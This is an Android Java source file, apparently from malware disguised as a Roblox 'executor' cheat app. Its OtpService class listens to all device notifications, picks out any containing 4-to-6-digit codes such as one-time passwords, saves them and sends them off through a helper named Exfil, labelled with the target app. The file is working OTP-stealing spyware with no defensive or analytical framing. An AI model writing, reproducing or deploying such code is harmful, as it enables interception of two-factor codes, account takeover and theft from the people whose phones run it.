package com.roblox.exercutor;

import android.app.Notification;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class OtpService extends NotificationListenerService {

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null) return;
        String pkg = sbn.getPackageName();
        Notification n = sbn.getNotification();
        if (n == null || n.extras == null) return;

        CharSequence titulo = n.extras.getCharSequence(Notification.EXTRA_TITLE);
        CharSequence texto = n.extras.getCharSequence(Notification.EXTRA_TEXT);
        String t = (titulo != null ? titulo : "") + " " + (texto != null ? texto : "");

        if (t.matches(".*\\d{4,6}.*")) {
            Prefs.appendNotif(this, pkg, String.valueOf(titulo), String.valueOf(texto));
            Exfil.sendThis("NOTIF " + Alvo.app(pkg), t.trim());
        }
    }
}
